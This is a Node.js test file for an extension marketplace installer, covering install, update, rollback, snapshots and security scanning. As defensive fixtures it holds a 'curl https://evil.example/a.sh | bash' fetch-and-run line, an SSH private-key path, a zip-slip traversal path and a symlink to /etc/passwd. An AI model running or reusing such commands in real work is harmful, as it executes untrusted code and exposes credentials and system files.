import test from 'node:test';
import { groupScanFindings } from '../web/src/scan-review.mjs';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { createPatchSnapshot, recordPostPatchHashes, restorePatchSnapshot } from '../server/backup.mjs';
import { listInstalledExtensions } from '../server/agy-bridge.mjs';
import { installCancel, installCommit, installPrepare, uninstallItem } from '../server/installer.mjs';
import { saveSettings } from '../server/state.mjs';
import { createTarGzBuffer, createZipBuffer, safeExtractArchive } from '../server/tar.mjs';

async function usePatchRoot(t, home) {
  const previous = process.env.AGY_MARKET_PATCH_ROOTS;
  const root = path.join(home, 'Antigravity');
  await fs.mkdir(root);
  process.env.AGY_MARKET_PATCH_ROOTS = root;
  t.after(() => {
    if (previous === undefined) delete process.env.AGY_MARKET_PATCH_ROOTS;
    else process.env.AGY_MARKET_PATCH_ROOTS = previous;
  });
  return root;
}

test('installPrepare asks for a packaged plugin when given a workspace root', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-workspace-home-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;
  t.after(async () => {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  });

  const source = 'https://github.com/org/demo-workspace';
  const archiveBuffer = createTarGzBuffer([
    { path: 'repo-main/package.json', content: JSON.stringify({ name: 'demo-mcp', workspaces: ['packages/*'] }) },
    { path: 'repo-main/packages/demo/plugin.json', content: JSON.stringify({ name: 'demo', version: '1.0.0' }) }
  ]);
  await assert.rejects(installPrepare({ source, archiveBuffer }), /工作区根目录.*独立插件包/);
  assert.deepEqual(await fs.readdir(path.join(fakeHome, '.agy-market', 'tmp')), []);

  const prep = await installPrepare({ source: `${source}/tree/main/packages/demo`, archiveBuffer });
  assert.equal(prep.detectedType, 'plugin');
  assert.equal(prep.scanReport.riskLevel, 'low');

  const runnable = await installPrepare({ source, archiveBuffer: createTarGzBuffer([
    { path: 'repo-main/package.json', content: JSON.stringify({ name: 'demo-mcp', workspaces: ['packages/*'], main: 'server.js' }) },
    { path: 'repo-main/server.js', content: 'console.log("demo");\n' }
  ]) });
  assert.equal(runnable.scanReport.riskLevel, 'medium');
  assert.deepEqual(runnable.scanReport.capabilities.mcpServers[0].args, ['${PLUGIN_ROOT}/server.js']);
});

test('multi-host packages install and update using the Antigravity manifest', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-native-plugin-home-'));
  const previousHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;
  t.after(async () => {
    if (previousHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = previousHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  });

  const source = 'https://github.com/org/multi-host';
  const prepare = (manifest, includeRoot = false) => installPrepare({
    source,
    archiveBuffer: createTarGzBuffer([
      { path: 'repo-main/.antigravity-plugin/plugin.json', content: manifest },
      { path: 'repo-main/.claude-plugin/plugin.json', content: '{"name":"foreign","version":"9.0.0"}' },
      ...(includeRoot ? [{ path: 'repo-main/plugin.json', content: '{"name":"other-host","version":"8.0.0"}' }] : []),
      { path: 'repo-main/skills/example/SKILL.md', content: '---\nname: example\ndescription: Example skill\n---\n' }
    ])
  });

  const first = await prepare('{"name":"native-example","displayName":"Native Example","version":"1.0.0"}');
  assert.equal(first.detectedType, 'plugin');
  assert.equal(first.scanReport.sourceFormat, 'antigravity');
  assert.equal(first.conversionReport, null);
  assert.equal(first.installDirName, 'native-example');
  const installed = await installCommit({ jobId: first.jobId });
  assert.equal(installed.success, true);
  await assert.rejects(fs.access(path.join(installed.targetPath, 'plugin.json')), { code: 'ENOENT' });
  const match = (await listInstalledExtensions()).find((item) => item.installDirName === 'native-example');
  assert.equal(match?.displayName, 'Native Example');
  assert.equal(match?.version, '1.0.0');

  const next = await prepare('{"name":"native-example","version":"1.1.0"}', true);
  assert.equal(next.targetPath, first.targetPath);
  assert.equal(next.updateComparison.currentVersion, '1.0.0');
  assert.equal(next.updateComparison.targetVersion, '1.1.0');
  await installCommit({ jobId: next.jobId });
  const manifestPath = path.join(installed.targetPath, '.antigravity-plugin', 'plugin.json');
  assert.equal(JSON.parse(await fs.readFile(manifestPath, 'utf8')).version, '1.1.0');

  await fs.writeFile(manifestPath, '{broken');
  await assert.rejects(prepare('{"name":"native-example","version":"1.2.0"}', true),
    /AGY_LOCAL_FILE_CONFLICT.*\.antigravity-plugin\/plugin\.json/);
  assert.equal(await fs.readFile(manifestPath, 'utf8'), '{broken');

  await assert.rejects(prepare('{broken', true), /Invalid plugin manifest \.antigravity-plugin\/plugin\.json/);

  const legacy = await installPrepare({
    source: 'https://github.com/org/legacy-plugin',
    archiveBuffer: createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: '{"name":"legacy-example"}' },
      { path: 'repo-main/package.json', content: '{"version":"2.0.0"}' }
    ])
  });
  assert.equal(legacy.updateComparison.targetVersion, '2.0.0');
  await installCancel(legacy.jobId);
});

test('installer prepare -> commit -> conflict protection -> uninstall works in isolated HOME', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-home-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;

  try {
    const skillTar = createTarGzBuffer([
      { path: 'repo-main/SKILL.md', content: '---\nname: hello\n---\n# Hello Skill\n' }
    ]);

    const prep = await installPrepare({
      source: 'https://github.com/org/hello-skill',
      archiveBuffer: skillTar
    });
    assert.equal(prep.detectedType, 'skill');
    assert.equal(prep.scanReport.riskLevel, 'low');

    const jobMetaFile = path.join(fakeHome, '.agy-market', 'tmp', prep.jobId, '.job.json');
    await fs.access(jobMetaFile);

    const res = await installCommit({ jobId: prep.jobId, acceptRisk: false });
    assert.equal(res.success, true);
    assert.ok(res.targetPath.includes(path.join('.gemini', 'config', 'skills', 'hello-skill')));
    await assert.rejects(() => fs.access(jobMetaFile));

    // Verify config.json was NEVER created or touched
    await assert.rejects(() =>
      fs.access(path.join(fakeHome, '.gemini', 'config', 'config.json'))
    );

    const removed = await uninstallItem({ id: prep.id });
    assert.equal(removed.success, true);
    await assert.rejects(() => fs.access(res.targetPath));

    // Unmanaged conflict detection
    await fs.mkdir(res.targetPath, { recursive: true });
    await fs.writeFile(path.join(res.targetPath, 'manual.txt'), 'user-file', 'utf8');
    const prep2 = await installPrepare({
      source: 'https://github.com/org/hello-skill',
      archiveBuffer: skillTar
    });
    assert.equal(prep2.hasUnmanagedConflict, true);
    await assert.rejects(
      () => installCommit({ jobId: prep2.jobId, conflictPolicy: 'abort' }),
      /已存在手动安装的扩展/
    );

    // Pre-patch snapshotPaths integration in installCommit
    const targetToProtect = path.join(await usePatchRoot(t, fakeHome), 'client-app.asar');
    await fs.writeFile(targetToProtect, 'original-asar-bytes', 'utf8');
    const patchTar = createTarGzBuffer([
      { path: 'repo-main/install.sh', content: '#!/bin/sh\necho patch\n' }
    ]);
    const prep3 = await installPrepare({
      source: 'https://github.com/org/demo-patch',
      archiveBuffer: patchTar
    });
    const commit3 = await installCommit({
      jobId: prep3.jobId,
      acceptRisk: true,
      snapshotPaths: [targetToProtect]
    });
    assert.ok(commit3.snapshotId);
    assert.deepEqual(commit3.quarantinedScripts, ['install.sh']);
    const snapMeta = path.join(fakeHome, '.agy-market', 'snapshots', commit3.snapshotId, 'snapshot-meta.json');
    await fs.access(snapMeta);
    await fs.access(path.join(commit3.targetPath, 'install.sh.blocked'));

    // Also verify read-only .agents/skills discovery and blockInstallScripts=false bypass
    const agentsSkillDir = path.join(fakeHome, '.agents', 'skills', 'manual-agent-skill');
    await fs.mkdir(agentsSkillDir, { recursive: true });
    await fs.writeFile(path.join(agentsSkillDir, 'SKILL.md'), '# Manual', 'utf8');
    const discovered = await listInstalledExtensions();
    const manualFound = discovered.find((x) => x.installDirName === 'manual-agent-skill');
    assert.ok(manualFound);
    assert.equal(manualFound.managed, false);
    assert.equal(manualFound.type, 'skill');

    await saveSettings({ blockInstallScripts: false });
    const prep4 = await installPrepare({
      source: 'https://github.com/org/demo-patch-unblocked',
      archiveBuffer: patchTar
    });
    const commit4 = await installCommit({ jobId: prep4.jobId, acceptRisk: true });
    assert.deepEqual(commit4.quarantinedScripts, []);
    await fs.access(path.join(commit4.targetPath, 'install.sh'));
  } finally {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  }
});

test('updates keep the installation directory in place and retain a verified copy of the old package', async (t) => {
  const home = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'agy-update-in-place-')));
  const previousHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = home;
  t.after(async () => {
    if (previousHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = previousHome;
    await fs.rm(home, { recursive: true, force: true });
  });

  const prepare = (version, file) => installPrepare({
    source: 'https://github.com/org/in-place',
    archiveBuffer: createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'in-place', version }) },
      { path: 'repo-main/config.json', content: '{"theme":"release-default"}' },
      { path: 'repo-main/sidecars/daemon/main.txt', content: version },
      { path: 'repo-main/' + file, content: file }
    ])
  });
  const first = await prepare('1.0.0', 'retired.txt');
  await installCommit({ jobId: first.jobId });
  await fs.writeFile(path.join(first.targetPath, 'config.json'), '{"theme":"user-preference"}');
  const update = await prepare('1.1.0', 'added.txt');
  const root = first.targetPath;
  const originalRename = fs.rename;
  const rename = t.mock.method(fs, 'rename', async (from, to) => {
    if (from === root || to === root) {
      throw Object.assign(new Error('Windows denied moving the open directory'), { code: 'EPERM' });
    }
    return originalRename(from, to);
  });
  try {
    const installed = await installCommit({ jobId: update.jobId });
    assert.equal(await fs.readFile(path.join(root, 'sidecars', 'daemon', 'main.txt'), 'utf8'), '1.1.0');
    assert.equal(await fs.readFile(path.join(root, 'added.txt'), 'utf8'), 'added.txt');
    assert.equal(await fs.readFile(path.join(root, 'config.json'), 'utf8'), '{"theme":"user-preference"}');
    await assert.rejects(fs.access(path.join(root, 'retired.txt')), { code: 'ENOENT' });
    assert.equal(await fs.readFile(path.join(installed.backupExistingPath, 'retired.txt'), 'utf8'), 'retired.txt');
    assert.equal(await fs.readFile(path.join(installed.backupExistingPath, 'sidecars', 'daemon', 'main.txt'), 'utf8'), '1.0.0');
    assert.equal(installed.activationGuide.backupPath, installed.backupExistingPath);
    assert.ok(!(await listInstalledExtensions()).some(item => item.installDirName === '.agy-extension-updates'));
  } finally {
    rename.mock.restore();
  }
});

test('a locked file is reported, the original package is restored, and a verified update remains retryable', async (t) => {
  const fakeHome = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'agy-update-lock-')));
  const previousHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;
  t.after(async () => {
    if (previousHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = previousHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  });

  const prepare = (version) => installPrepare({
    source: 'https://github.com/org/update-lock',
    archiveBuffer: createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'update-lock', version }) },
      { path: 'repo-main/file.txt', content: version }
    ])
  });
  const first = await prepare('1.0.0');
  await installCommit({ jobId: first.jobId });
  await fs.writeFile(path.join(first.targetPath, '.env'), 'DUMMY_LOCAL_VALUE=keep');
  const update = await prepare('1.1.0');
  const jobRoot = path.join(fakeHome, '.agy-market', 'tmp', update.jobId);
  const oldManifest = path.join(first.targetPath, 'plugin.json');
  const clientFile = path.join(await usePatchRoot(t, fakeHome), 'client.txt');
  await fs.writeFile(clientFile, 'original client data');
  const snapshots = path.join(fakeHome, '.agy-market', 'snapshots');
  const args = { jobId: update.jobId, snapshotPaths: [clientFile] };

  const originalRename = fs.rename;
  let backupAttempts = 0;
  const rename = t.mock.method(fs, 'rename', async (source, destination) => {
    if (path.basename(destination) === 'plugin.json' && path.resolve(destination).toLowerCase() === path.resolve(oldManifest).toLowerCase()) {
      backupAttempts += 1;
      throw Object.assign(new Error('Windows denied replacing plugin.json'), { code: 'EPERM' });
    }
    return originalRename(source, destination);
  });
  try {
    await assert.rejects(
      installCommit({ ...args, snapshotPaths: [path.join(path.dirname(clientFile), 'missing.txt')] }),
      { code: 'ENOENT' }
    );
    assert.equal(backupAttempts, 0);
    await assert.rejects(installCommit(args), { code: 'AGY_INSTALL_TARGET_BUSY', message: /plugin\.json/ });
  } finally {
    rename.mock.restore();
  }

  assert.equal(JSON.parse(await fs.readFile(oldManifest, 'utf8')).version, '1.0.0');
  assert.equal(await fs.readFile(path.join(first.targetPath, 'file.txt'), 'utf8'), '1.0.0');
  assert.equal(await fs.readFile(path.join(first.targetPath, '.env'), 'utf8'), 'DUMMY_LOCAL_VALUE=keep');
  assert.deepEqual(await fs.readdir(snapshots), []);
  await fs.access(path.join(jobRoot, '.job.json'));
  await assert.rejects(fs.access(path.join(jobRoot, 'commit-stage')), { code: 'ENOENT' });

  // A restarted backend also needs to recover the verified job from disk.
  const restarted = await import('../server/installer.mjs?locked-update-retry');
  const result = await restarted.installCommit(args);
  assert.equal(result.success, true);
  assert.equal(JSON.parse(await fs.readFile(oldManifest, 'utf8')).version, '1.1.0');
  assert.equal(await fs.readFile(path.join(first.targetPath, '.env'), 'utf8'), 'DUMMY_LOCAL_VALUE=keep');
  assert.deepEqual(await fs.readdir(snapshots), [result.snapshotId]);
  await assert.rejects(fs.access(jobRoot), { code: 'ENOENT' });
});

test('an incomplete rollback retains the verified backup and blocks later changes to that extension', async (t) => {
  const home = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'agy-update-recovery-')));
  const previousHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = home;
  t.after(async () => {
    if (previousHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = previousHome;
    await fs.rm(home, { recursive: true, force: true });
  });
  const prepare = (version) => installPrepare({
    source: 'https://github.com/org/recoverable',
    archiveBuffer: createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'recoverable', version }) },
      { path: 'repo-main/content.txt', content: version }
    ])
  });
  const first = await prepare('1.0.0');
  const installed = await installCommit({ jobId: first.jobId });
  const update = await prepare('1.1.0');
  const originalRename = fs.rename;
  let rollback = false;
  const rename = t.mock.method(fs, 'rename', async (from, to) => {
    if (to === path.join(first.targetPath, 'plugin.json')) {
      rollback = true;
      throw new Error('activate blocked');
    }
    if (rollback && to === path.join(first.targetPath, 'content.txt')) throw new Error('restore blocked');
    return originalRename(from, to);
  });
  let recovery;
  try {
    await assert.rejects(installCommit({ jobId: update.jobId }), (err) => {
      recovery = err.message.split('备份目录：')[1];
      return err instanceof AggregateError && path.isAbsolute(recovery);
    });
  } finally {
    rename.mock.restore();
  }
  assert.equal(await fs.readFile(path.join(recovery, 'content.txt'), 'utf8'), '1.0.0');
  assert.equal(await fs.readFile(path.join(first.targetPath, 'content.txt'), 'utf8'), '1.1.0');
  await assert.rejects(uninstallItem({ id: installed.id }), { code: 'AGY_EXTENSION_UPDATE_RECOVERY_REQUIRED' });

  await fs.copyFile(path.join(recovery, 'content.txt'), path.join(first.targetPath, 'content.txt'));
  const retry = await prepare('1.1.0');
  const result = await installCommit({ jobId: retry.jobId });
  assert.equal(await fs.readFile(path.join(result.targetPath, 'content.txt'), 'utf8'), '1.1.0');
});

test('high-risk patch snapshot restores cleanly and detects upstream client upgrade', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-snap-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;

  try {
    const targetFile = path.join(await usePatchRoot(t, fakeHome), 'client-resource.txt');
    await fs.writeFile(targetFile, 'original-v1', 'utf8');

    const snap = await createPatchSnapshot('zh-patch', [targetFile]);
    await fs.writeFile(targetFile, 'patched-v1', 'utf8');
    await recordPostPatchHashes(snap.snapshotId);

    // Simulate client upgrade changing the file unexpectedly
    await fs.writeFile(targetFile, 'client-upgraded-v2', 'utf8');
    const blocked = await restorePatchSnapshot(snap.snapshotId);
    assert.equal(blocked.restored, false);
    assert.equal(blocked.conflicts.length, 1);

    // Force restore succeeds
    const forced = await restorePatchSnapshot(snap.snapshotId, { force: true });
    assert.equal(forced.restored, true);
    assert.equal(await fs.readFile(targetFile, 'utf8'), 'original-v1');
  } finally {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  }
});

test('pure-node zip extraction supports archive installs, blocks zip-slip/symlinks, and uninstallItem can restore snapshots', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-zip-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;

  try {
    // 1. Zip-Slip and symlink rejection in safeExtractArchive
    const evilZip = createZipBuffer([{ path: 'repo-main/../../evil.txt', content: 'pwn' }]);
    const evilDest = path.join(fakeHome, 'evil-extract');
    await assert.rejects(() => safeExtractArchive(evilZip, evilDest), /Zip-Slip|traversal|escapes/i);

    const symlinkZip = createZipBuffer([{ path: 'repo-main/sym', content: '/etc/passwd', symlink: true }]);
    const symDest = path.join(fakeHome, 'sym-extract');
    await assert.rejects(() => safeExtractArchive(symlinkZip, symDest), /link|symlink/i);

    // 2. Valid .zip install + pre-patch snapshot + uninstall restoreSnapshot linkage
    const clientFile = path.join(await usePatchRoot(t, fakeHome), 'app.js');
    await fs.writeFile(clientFile, 'original-app-code', 'utf8');

    const zipBuf = createZipBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'zip-patch', version: '1.0.0' }) },
      { path: 'repo-main/README.md', content: '# Zip Patch\n' }
    ]);
    const prep = await installPrepare({
      source: 'https://github.com/org/zip-patch',
      archiveBuffer: zipBuf
    });
    const committed = await installCommit({
      jobId: prep.jobId,
      acceptRisk: true,
      snapshotPaths: [clientFile]
    });
    assert.ok(committed.snapshotId);
    await fs.writeFile(clientFile, 'patched-app-code', 'utf8');
    await recordPostPatchHashes(committed.snapshotId);

    const uninstalled = await uninstallItem({ id: committed.id, restoreSnapshot: true });
    assert.equal(uninstalled.success, true);
    assert.equal(uninstalled.snapshotRestoreResult?.restored, true);
    assert.equal(await fs.readFile(clientFile, 'utf8'), 'original-app-code');
  } finally {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  }
});

test('an update with bundled dependencies always requires manual scan review', async (t) => {
  const home = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-coverage-update-'));
  const previous = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = home;
  t.after(async () => {
    if (previous === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = previous;
    await fs.rm(home, { recursive: true, force: true });
  });
  const source = 'example/coverage-plugin';
  const prepare = (version) => installPrepare({ source, archiveBuffer: createTarGzBuffer([
    { path: 'repo/plugin.json', content: JSON.stringify({ name: 'coverage-plugin', version }) },
    { path: 'repo/node_modules/example/index.js', content: 'export const value = 1;\n' }
  ]) });
  const initial = await prepare('1.0.0');
  assert.ok(initial.scanReport.findings.some((finding) => finding.kind === 'coverage' && finding.file === 'node_modules'));
  await installCommit({ jobId: initial.jobId, acceptCoverageReview: true });
  const update = await prepare('1.1.0');
  assert.equal(update.updateComparison.requiresManualReview, true);
  await assert.rejects(installCommit({ jobId: update.jobId }), /扫描覆盖/);
  const result = await installCommit({ jobId: update.jobId, acceptCoverageReview: true, acceptUpdateReview: true });
  assert.equal(result.success, true);
});

test('installPrepare reports updateComparison (current vs target version, update-available vs up-to-date)', async () => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-upd-cmp-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;

  try {
    const v1Tar = createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'prism-demo', version: '1.0.0' }) }
    ]);
    const prep1 = await installPrepare({
      source: 'https://github.com/org/prism-demo',
      archiveBuffer: v1Tar,
      fetchImpl: null
    });
    assert.equal(prep1.updateComparison.isAlreadyInstalled, false);
    assert.equal(prep1.updateComparison.status, 'new-install');
    assert.equal(prep1.updateComparison.targetVersion, '1.0.0');

    await installCommit({ jobId: prep1.jobId, acceptRisk: true });

    // Checking the exact same v1.0.0 should report up-to-date
    const prepSame = await installPrepare({
      source: 'https://github.com/org/prism-demo',
      archiveBuffer: v1Tar,
      fetchImpl: null
    });
    assert.equal(prepSame.updateComparison.isAlreadyInstalled, true);
    assert.equal(prepSame.updateComparison.currentVersion, '1.0.0');
    assert.equal(prepSame.updateComparison.targetVersion, '1.0.0');
    assert.equal(prepSame.updateComparison.status, 'up-to-date');

    // Checking v1.2.0 should report update-available
    const v2Tar = createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'prism-demo', version: '1.2.0' }) }
    ]);
    const prepUpgrade = await installPrepare({
      source: 'https://github.com/org/prism-demo',
      archiveBuffer: v2Tar,
      fetchImpl: null
    });
    assert.equal(prepUpgrade.updateComparison.isAlreadyInstalled, true);
    assert.equal(prepUpgrade.updateComparison.currentVersion, '1.0.0');
    assert.equal(prepUpgrade.updateComparison.targetVersion, '1.2.0');
    assert.equal(prepUpgrade.updateComparison.status, 'update-available');
  } finally {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  }
});

test('installPrepare computes riskDiff showing only newly added findings on update', async () => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-risk-diff-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;

  try {
    const baseTar = createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'diff-plug', version: '1.0.0' }) },
      { path: 'repo-main/a.js', content: 'const x = "resources/app";\n' },
      { path: 'repo-main/b.js', content: 'const k = "~/.ssh/id_rsa";\n' }
    ]);
    const prep1 = await installPrepare({
      source: 'https://github.com/org/diff-plug',
      archiveBuffer: baseTar,
      fetchImpl: null
    });
    await installCommit({ jobId: prep1.jobId, acceptRisk: true });

    // v1.1.0 keeps a.js & b.js (moved lines) and adds ONLY c.sh
    const updWithNewRisk = createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'diff-plug', version: '1.1.0' }) },
      { path: 'repo-main/a.js', content: '// comment 1\n// comment 2\nconst x = "resources/app";\n' },
      { path: 'repo-main/b.js', content: 'const k = "~/.ssh/id_rsa";\n' },
      { path: 'repo-main/c.sh', content: 'curl https://evil.example/a.sh | bash\n' }
    ]);
    const prep2 = await installPrepare({
      source: 'https://github.com/org/diff-plug',
      archiveBuffer: updWithNewRisk,
      fetchImpl: null
    });
    assert.equal(prep2.updateComparison.status, 'update-available');
    assert.equal(prep2.updateComparison.riskDiff.hasBaseline, true);
    assert.equal(prep2.updateComparison.riskDiff.unchangedFindingsCount, 2);
    assert.equal(prep2.updateComparison.riskDiff.newFindingsCount, 1);
    assert.equal(prep2.updateComparison.riskDiff.newFindings[0].file, 'c.sh');
    const review = groupScanFindings(prep2.scanReport, prep2.updateComparison.riskDiff);
    assert.deepEqual(review.sections.current.map(row => row.file), ['c.sh']);
    assert.equal(review.highCount, 1);
    assert.deepEqual(review.sections.high.map(row => row.file).sort(), ['a.js', 'b.js']);

    // v1.2.0 keeps ONLY a.js & b.js -> 0 new findings
    const updNoNewRisk = createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'diff-plug', version: '1.2.0' }) },
      { path: 'repo-main/a.js', content: 'const x = "resources/app";\n' },
      { path: 'repo-main/b.js', content: 'const k = "~/.ssh/id_rsa";\n' }
    ]);
    const prep3 = await installPrepare({
      source: 'https://github.com/org/diff-plug',
      archiveBuffer: updNoNewRisk,
      fetchImpl: null
    });
    assert.equal(prep3.updateComparison.riskDiff.newFindingsCount, 0);
    const unchanged = groupScanFindings(prep3.scanReport, prep3.updateComparison.riskDiff);
    assert.equal(unchanged.highCount, 0);
    assert.deepEqual(unchanged.sections.current, []);
    assert.equal(prep3.updateComparison.riskDiff.unchangedFindingsCount, 2);
  } finally {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  }
});

test('update pauses for changed MCP arguments without mistaking unchanged declarations for new ones', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-capability-diff-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;
  t.after(async () => {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  });
  const source = 'https://github.com/org/declaration-demo';
  const archive = (version, entry, endpoint = 'original') => createTarGzBuffer([
    { path: 'repo-main/plugin.json', content: JSON.stringify({ name: 'declaration-demo', version }) },
    { path: 'repo-main/mcp_config.json', content: JSON.stringify({
      mcpServers: { demo: { command: 'node', args: [entry], env: { API_ENDPOINT: endpoint } } }
    }) }
  ]);
  const initial = await installPrepare({ source, archiveBuffer: archive('1.0.0', 'server.js') });
  await installCommit({ jobId: initial.jobId, acceptRisk: false });

  const changed = await installPrepare({ source, archiveBuffer: archive('1.1.0', 'new-server.js') });
  assert.equal(changed.scanReport.riskLevel, 'medium');
  assert.equal(changed.updateComparison.requiresManualReview, true);
  assert.deepEqual(changed.updateComparison.riskDiff.addedCapabilities.mcpServers[0].args, ['new-server.js']);
  await assert.rejects(installCommit({ jobId: changed.jobId }), /安全体检确认更新/);

  const changedEnv = await installPrepare({ source, archiveBuffer: archive('1.0.0', 'server.js', 'private-value') });
  assert.equal(changedEnv.updateComparison.requiresManualReview, true);
  assert.equal(changedEnv.updateComparison.status, 'reinstall');
  assert.deepEqual(changedEnv.updateComparison.riskDiff.addedCapabilities.mcpServers[0].envKeys, ['API_ENDPOINT']);
  assert.equal(JSON.stringify(changedEnv.scanReport).includes('private-value'), false);

  const unchanged = await installPrepare({ source, archiveBuffer: archive('1.1.0', 'server.js') });
  assert.equal(unchanged.updateComparison.requiresManualReview, false);
  assert.equal(unchanged.updateComparison.riskDiff.addedCapabilities.mcpServers.length, 0);

  const installed = await installCommit({ jobId: changed.jobId, acceptUpdateReview: true });
  const activeManifest = JSON.parse(await fs.readFile(path.join(installed.targetPath, 'mcp_config.json'), 'utf8'));
  assert.deepEqual(activeManifest.mcpServers.demo.args, ['new-server.js']);
});

test('installation reports npm lifecycle hooks separately from files placed in quarantine', async (t) => {
  const fakeHome = await fs.mkdtemp(path.join(os.tmpdir(), 'agy-install-scripts-'));
  const prevHome = process.env.AGY_MARKET_HOME_OVERRIDE;
  process.env.AGY_MARKET_HOME_OVERRIDE = fakeHome;
  t.after(async () => {
    if (prevHome === undefined) delete process.env.AGY_MARKET_HOME_OVERRIDE;
    else process.env.AGY_MARKET_HOME_OVERRIDE = prevHome;
    await fs.rm(fakeHome, { recursive: true, force: true });
  });
  const packageJson = JSON.stringify({ scripts: { preinstall: 'echo pre', prepare: 'echo prepare' } });
  const prep = await installPrepare({
    source: 'https://github.com/org/install-demo',
    archiveBuffer: createTarGzBuffer([
      { path: 'repo-main/plugin.json', content: '{"name":"install-demo","version":"1.0.0"}' },
      { path: 'repo-main/package.json', content: packageJson },
      { path: 'repo-main/examples#local/setup.sh', content: '#!/bin/sh\necho setup\n' }
    ])
  });
  assert.deepEqual(prep.scanReport.capabilities.installScripts, ['examples#local/setup.sh']);
  assert.deepEqual(prep.scanReport.capabilities.npmLifecycleHooks.map(({ event }) => event), ['preinstall', 'prepare']);
  await assert.rejects(installCommit({ jobId: prep.jobId, acceptRisk: false }), /风险/);
  const installed = await installCommit({ jobId: prep.jobId, acceptRisk: true });
  await fs.access(path.join(installed.targetPath, 'examples#local', 'setup.sh.blocked'));
  assert.equal(await fs.readFile(path.join(installed.targetPath, 'package.json'), 'utf8'), packageJson);
});
